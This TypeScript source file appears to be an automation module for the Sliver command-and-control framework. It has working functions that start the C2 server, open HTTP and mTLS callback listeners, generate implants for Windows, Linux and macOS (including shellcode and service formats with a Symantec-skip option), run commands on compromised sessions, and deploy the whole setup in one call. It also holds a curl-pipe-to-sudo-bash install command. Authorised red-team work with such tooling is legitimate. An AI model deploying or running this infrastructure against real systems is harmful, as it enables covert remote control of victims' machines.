/**
 * Sliver C2 Integration Module
 *
 * Automation interface for the Sliver C2 framework:
 * - Session management (list, interact, kill)
 * - Beacon management
 * - Listener configuration (HTTP/S, DNS, mTLS)
 * - Implant generation
 * - Command execution via Sliver gRPC API
 *
 * All functions are async, error-safe, and return structured results.
 */

import { randomUUID } from "node:crypto";
import { spawn, type ChildProcess } from "node:child_process";
import { existsSync } from "node:fs";
import { mkdir, writeFile } from "node:fs/promises";
import * as path from "node:path";

// ── Types ────────────────────────────────────────────────────────

export interface SliverConfig {
  /** Path to sliver-server binary */
  serverBinary?: string;
  /** Path to sliver-client binary */
  clientBinary?: string;
  /** Server operator name */
  operatorName?: string;
  /** Listen address for gRPC */
  listenAddress?: string;
  /** Working directory for Sliver data */
  dataDir?: string;
}

export interface ImplantConfig {
  name: string;
  os: "windows" | "linux" | "darwin";
  arch: "amd64" | "arm64" | "386";
  format: "exe" | "shared" | "shellcode" | "service";
  mtlsHost?: string;
  mtlsPort?: number;
  httpHost?: string;
  httpPort?: number;
  pollIntervalSec?: number;
  jitterSec?: number;
  maxErrors?: number;
  limitDomain?: string;
  limitHostname?: string;
  limitUsername?: string;
  limitDatetime?: string;
  skipSymantec?: boolean;
  debug?: boolean;
  connectionStrategy?: "always" | "failover";
}

export interface SessionInfo {
  id: string;
  name: string;
  uuid: string;
  hostname: string;
  username: string;
  uid: string;
  gid: string;
  pid: number;
  os: string;
  arch: string;
  transport: string;
  remoteAddress: string;
  lastCheckin: string;
  isBeacon: boolean;
  activeC2: string;
  proxyUrl?: string;
}

export interface ListenerSpec {
  name: string;
  protocol: "http" | "https" | "dns" | "mtls" | "wg";
  host: string;
  port: number;
  running: boolean;
}

export interface C2ActionResult {
  ok: boolean;
  sessions?: SessionInfo[];
  session?: SessionInfo;
  listeners?: ListenerSpec[];
  implantPath?: string;
  commandOutput?: string;
  error?: string;
  durationMs: number;
  summary: string;
}

interface SliverCLI {
  binary: string;
  args: string[];
  cwd?: string;
}

// ── Defaults ──────────────────────────────────────────────────────

const DEFAULT_DATA_DIR = path.join(".harness", "sliver");
const DEFAULT_SERVER_BINARY = "/usr/local/bin/sliver-server";
const DEFAULT_CLIENT_BINARY = "/usr/local/bin/sliver-client";
const DEFAULT_GRPC_ADDRESS = "127.0.0.1:31337";

// ── Sliver CLI Wrapper ────────────────────────────────────────────

function buildClientExec(config: SliverConfig): SliverCLI {
  const binary = config.clientBinary ?? DEFAULT_CLIENT_BINARY;
  const operatorName = config.operatorName ?? "harness";
  const address = config.listenAddress ?? DEFAULT_GRPC_ADDRESS;
  const dataDir = config.dataDir ?? DEFAULT_DATA_DIR;

  return {
    binary,
    args: [
      "--server", address,
      "--name", operatorName,
      "--data", dataDir,
    ],
  };
}

function buildServerExec(config: SliverConfig): SliverCLI {
  const binary = config.serverBinary ?? DEFAULT_SERVER_BINARY;
  const dataDir = config.dataDir ?? DEFAULT_DATA_DIR;
  const address = config.listenAddress ?? "0.0.0.0:31337";

  return {
    binary,
    args: [
      "--daemon",
      "--lhost", address.split(":")[0] ?? "0.0.0.0",
      "--lport", address.split(":")[1] ?? "31337",
      "--data", dataDir,
    ],
    cwd: dataDir,
  };
}

async function runSliverCommand(
  exec: SliverCLI,
  subcommand: string[],
  timeoutMs: number,
): Promise<{ stdout: string; stderr: string; exitCode: number | null }> {
  return new Promise((resolve) => {
    const proc = spawn(exec.binary, [...exec.args, ...subcommand], {
      cwd: exec.cwd ?? process.cwd(),
      timeout: timeoutMs,
      stdio: ["pipe", "pipe", "pipe"],
    });

    let stdout = "";
    let stderr = "";

    proc.stdout?.on("data", (chunk: Buffer) => {
      stdout += chunk.toString();
    });
    proc.stderr?.on("data", (chunk: Buffer) => {
      stderr += chunk.toString();
    });

    proc.on("close", (exitCode) => {
      resolve({ stdout, stderr, exitCode });
    });
    proc.on("error", (err) => {
      resolve({ stdout, stderr: String(err), exitCode: null });
    });
  });
}

// ── Server Management ─────────────────────────────────────────────

let serverProcess: ChildProcess | null = null;

/**
 * Start the Sliver server process. Returns the server log output.
 */
export async function startSliverServer(
  config?: SliverConfig,
): Promise<C2ActionResult> {
  const startedAt = Date.now();
  const dataDir = config?.dataDir ?? DEFAULT_DATA_DIR;
  const binary = config?.serverBinary ?? DEFAULT_SERVER_BINARY;

  if (!existsSync(binary)) {
    return {
      ok: false,
      durationMs: Date.now() - startedAt,
      summary: "Sliver server binary not found",
      error: `sliver-server not found at ${binary}. Install: curl https://sliver.sh/install | sudo bash`,
    };
  }

  if (serverProcess) {
    return {
      ok: true,
      durationMs: Date.now() - startedAt,
      summary: "Sliver server already running",
    };
  }

  try {
    await mkdir(dataDir, { recursive: true });
    const exec = buildServerExec(config ?? {});
    const proc = spawn(exec.binary, exec.args, {
      cwd: exec.cwd ?? process.cwd(),
      stdio: ["ignore", "pipe", "pipe"],
      detached: false,
    });

    serverProcess = proc;

    // Wait a moment for startup
    await new Promise((resolve) => setTimeout(resolve, 1500));

    return {
      ok: true,
      durationMs: Date.now() - startedAt,
      summary: `Sliver server started (PID ${proc.pid})`,
    };
  } catch (err) {
    return {
      ok: false,
      durationMs: Date.now() - startedAt,
      summary: "Failed to start Sliver server",
      error: err instanceof Error ? err.message : String(err),
    };
  }
}

/**
 * Stop the Sliver server process.
 */
export async function stopSliverServer(): Promise<C2ActionResult> {
  const startedAt = Date.now();

  if (!serverProcess) {
    return {
      ok: false,
      durationMs: Date.now() - startedAt,
      summary: "No Sliver server running",
      error: "Server not started",
    };
  }

  try {
    serverProcess.kill("SIGTERM");
    serverProcess = null;

    return {
      ok: true,
      durationMs: Date.now() - startedAt,
      summary: "Sliver server stopped",
    };
  } catch (err) {
    return {
      ok: false,
      durationMs: Date.now() - startedAt,
      summary: "Failed to stop Sliver server",
      error: err instanceof Error ? err.message : String(err),
    };
  }
}

// ── Session Management ────────────────────────────────────────────

/**
 * List active Sliver sessions.
 */
export async function listSliverSessions(
  config?: SliverConfig,
): Promise<C2ActionResult> {
  const startedAt = Date.now();
  const exec = buildClientExec(config ?? {});

  try {
    // Generate operator config first if needed
    const { stdout, stderr, exitCode } = await runSliverCommand(
      exec,
      ["sessions", "--watch=false", "--filter", "online"],
      10_000,
    );

    // exitCode is null when the process failed to spawn (e.g. the client
    // binary is missing) or was killed by the timeout — neither is a clean
    // run, so treat anything other than 0 as a failure rather than parsing
    // empty output as "0 sessions" and reporting a false success.
    if (exitCode !== 0) {
      return {
        ok: false,
        durationMs: Date.now() - startedAt,
        summary: "Failed to list sessions",
        error: (stderr || "sliver client did not run (is it installed and configured?)").slice(0, 500),
      };
    }

    const sessions: SessionInfo[] = [];
    // Parse the Sliver CLI table output
    const lines = stdout.split("\n");
    for (const line of lines) {
      // Sliver output format: ID  Name  Hostname  OS  Transport  RemoteAddress  LastCheckin
      const parts = line.trim().split(/\s{2,}/);
      if (parts.length >= 6 && parts[0] !== "ID") {
        const id = parts[0];
        if (!id) continue;
        sessions.push({
          id,
          name: parts[1] ?? "",
          uuid: id,
          hostname: parts[2] ?? "",
          username: "",
          uid: "",
          gid: "",
          pid: 0,
          os: parts[3] ?? "",
          arch: "",
          transport: parts[4] ?? "",
          remoteAddress: parts[5] ?? "",
          lastCheckin: parts[6] ?? "",
          isBeacon: false,
          activeC2: parts[4] ?? "",
        });
      }
    }

    return {
      ok: true,
      sessions,
      durationMs: Date.now() - startedAt,
      summary: `${sessions.length} active session(s)`,
    };
  } catch (err) {
    return {
      ok: false,
      durationMs: Date.now() - startedAt,
      summary: "Failed to list sessions",
      error: err instanceof Error ? err.message : String(err),
    };
  }
}

/**
 * Interact with a session and execute a command.
 */
export async function sliverExecCommand(
  sessionId: string,
  command: string,
  config?: SliverConfig,
): Promise<C2ActionResult> {
  const startedAt = Date.now();
  const exec = buildClientExec(config ?? {});

  // Use the "use session" + "execute" pattern
  const fullCmd = `use session ${sessionId}\nexecute ${command}\nexit\n`;

  try {
    const proc = spawn(exec.binary, [...exec.args], {
      stdio: ["pipe", "pipe", "pipe"],
    });

    let stdout = "";
    let stderr = "";

    proc.stdin?.write(fullCmd);
    proc.stdin?.end();

    proc.stdout?.on("data", (chunk: Buffer) => {
      stdout += chunk.toString();
    });
    proc.stderr?.on("data", (chunk: Buffer) => {
      stderr += chunk.toString();
    });

    await new Promise<void>((resolve, reject) => {
      proc.on("close", () => resolve());
      proc.on("error", reject);
      setTimeout(() => { proc.kill(); resolve(); }, 15_000);
    });

    return {
      ok: true,
      commandOutput: stdout.slice(0, 2000),
      durationMs: Date.now() - startedAt,
      summary: `Command executed on session ${sessionId}`,
    };
  } catch (err) {
    return {
      ok: false,
      durationMs: Date.now() - startedAt,
      summary: "Failed to execute command",
      error: err instanceof Error ? err.message : String(err),
    };
  }
}

/**
 * Kill a session by ID.
 */
export async function killSliverSession(
  sessionId: string,
  config?: SliverConfig,
): Promise<C2ActionResult> {
  const startedAt = Date.now();
  const exec = buildClientExec(config ?? {});

  try {
    const { stdout, stderr, exitCode } = await runSliverCommand(
      exec,
      ["sessions", "--kill", sessionId],
      10_000,
    );

    if (exitCode !== 0) {
      return {
        ok: false,
        durationMs: Date.now() - startedAt,
        summary: "Failed to kill session",
        error: stderr.slice(0, 300),
      };
    }

    return {
      ok: true,
      durationMs: Date.now() - startedAt,
      summary: `Session ${sessionId} killed`,
    };
  } catch (err) {
    return {
      ok: false,
      durationMs: Date.now() - startedAt,
      summary: "Failed to kill session",
      error: err instanceof Error ? err.message : String(err),
    };
  }
}

// ── Listener Management ───────────────────────────────────────────

/**
 * Start an HTTP/S listener for implants to connect back to.
 */
export async function startHttpListener(
  host: string,
  port: number,
  useTls: boolean,
  config?: SliverConfig,
): Promise<C2ActionResult> {
  const startedAt = Date.now();
  const exec = buildClientExec(config ?? {});

  const subcommand = useTls
    ? ["mtls", "--lhost", host, "--lport", String(port)]
    : ["http", "--lhost", host, "--lport", String(port)];

  try {
    const { stdout, stderr, exitCode } = await runSliverCommand(
      exec,
      subcommand,
      10_000,
    );

    if (exitCode !== 0) {
      return {
        ok: false,
        durationMs: Date.now() - startedAt,
        summary: "Failed to start listener",
        error: stderr.slice(0, 300),
      };
    }

    return {
      ok: true,
      listeners: [{
        name: useTls ? `mtls-${port}` : `http-${port}`,
        protocol: useTls ? "mtls" : "http",
        host,
        port,
        running: true,
      }],
      durationMs: Date.now() - startedAt,
      summary: `Listener started on ${host}:${port} (${useTls ? "mTLS" : "HTTP"})`,
    };
  } catch (err) {
    return {
      ok: false,
      durationMs: Date.now() - startedAt,
      summary: "Failed to start listener",
      error: err instanceof Error ? err.message : String(err),
    };
  }
}

// ── Implant Generation ────────────────────────────────────────────

/**
 * Generate a Sliver implant binary for a target OS/arch.
 */
export async function generateImplant(
  config: ImplantConfig,
  sliverConfig?: SliverConfig,
): Promise<C2ActionResult> {
  const startedAt = Date.now();
  const exec = buildClientExec(sliverConfig ?? {});

  const args: string[] = [
    "generate",
    "--name", config.name,
    "--os", config.os,
    "--arch", config.arch === "amd64" ? "amd64" : config.arch === "arm64" ? "arm64" : "386",
    "--format", config.format,
  ];

  if (config.mtlsHost) args.push("--mtls", `${config.mtlsHost}:${config.mtlsPort ?? 8888}`);
  if (config.httpHost) args.push("--http", `${config.httpHost}:${config.httpPort ?? 80}`);
  if (config.pollIntervalSec) args.push("--poll-interval", String(config.pollIntervalSec));
  if (config.jitterSec) args.push("--jitter", String(config.jitterSec));
  if (config.maxErrors) args.push("--max-errors", String(config.maxErrors));
  if (config.limitDomain) args.push("--limit-domain", config.limitDomain);
  if (config.limitHostname) args.push("--limit-hostname", config.limitHostname);
  if (config.limitUsername) args.push("--limit-username", config.limitUsername);
  if (config.limitDatetime) args.push("--limit-datetime", config.limitDatetime);
  if (config.skipSymantec) args.push("--skip-symantec");
  if (config.debug) args.push("--debug");
  if (config.connectionStrategy) args.push("--connection-strategy", config.connectionStrategy);

  try {
    const { stdout, stderr, exitCode } = await runSliverCommand(exec, args, 30_000);

    if (exitCode !== 0) {
      return {
        ok: false,
        durationMs: Date.now() - startedAt,
        summary: "Failed to generate implant",
        error: stderr.slice(0, 500),
      };
    }

    // Sliver prints the output path in stdout
    const pathMatch = stdout.match(/saved to\s+(.+)/i);
    const implantPath = pathMatch?.[1]?.trim() ?? `implants/${config.name}_${config.os}_${config.arch}`;

    return {
      ok: true,
      implantPath,
      durationMs: Date.now() - startedAt,
      summary: `Implant "${config.name}" generated for ${config.os}/${config.arch}`,
    };
  } catch (err) {
    return {
      ok: false,
      durationMs: Date.now() - startedAt,
      summary: "Failed to generate implant",
      error: err instanceof Error ? err.message : String(err),
    };
  }
}

// ── High-Level Orchestration ──────────────────────────────────────

export interface C2Deployment {
  serverConfig?: SliverConfig;
  listeners?: Array<{ host: string; port: number; protocol: "http" | "mtls" }>;
  implants?: ImplantConfig[];
}

/**
 * Full C2 deployment: start server, configure listeners, generate implants.
 */
export async function deployC2(
  deployment: C2Deployment,
): Promise<C2ActionResult & { listenerResults?: C2ActionResult[]; implantResults?: C2ActionResult[] }> {
  const startedAt = Date.now();

  // 1. Start server
  const serverResult = await startSliverServer(deployment.serverConfig);
  if (!serverResult.ok) {
    return {
      ...serverResult,
      durationMs: Date.now() - startedAt,
      summary: "C2 deployment failed at server start",
    };
  }

  // 2. Start listeners
  const listenerResults: C2ActionResult[] = [];
  if (deployment.listeners) {
    for (const l of deployment.listeners) {
      const result = await startHttpListener(
        l.host,
        l.port,
        l.protocol === "mtls",
        deployment.serverConfig,
      );
      listenerResults.push(result);
    }
  }

  // 3. Generate implants
  const implantResults: C2ActionResult[] = [];
  if (deployment.implants) {
    for (const implant of deployment.implants) {
      const result = await generateImplant(implant, deployment.serverConfig);
      implantResults.push(result);
    }
  }

  return {
    ok: true,
    listenerResults,
    implantResults,
    durationMs: Date.now() - startedAt,
    summary: `C2 deployed: ${listenerResults.length} listener(s), ${implantResults.length} implant(s)`,
  };
}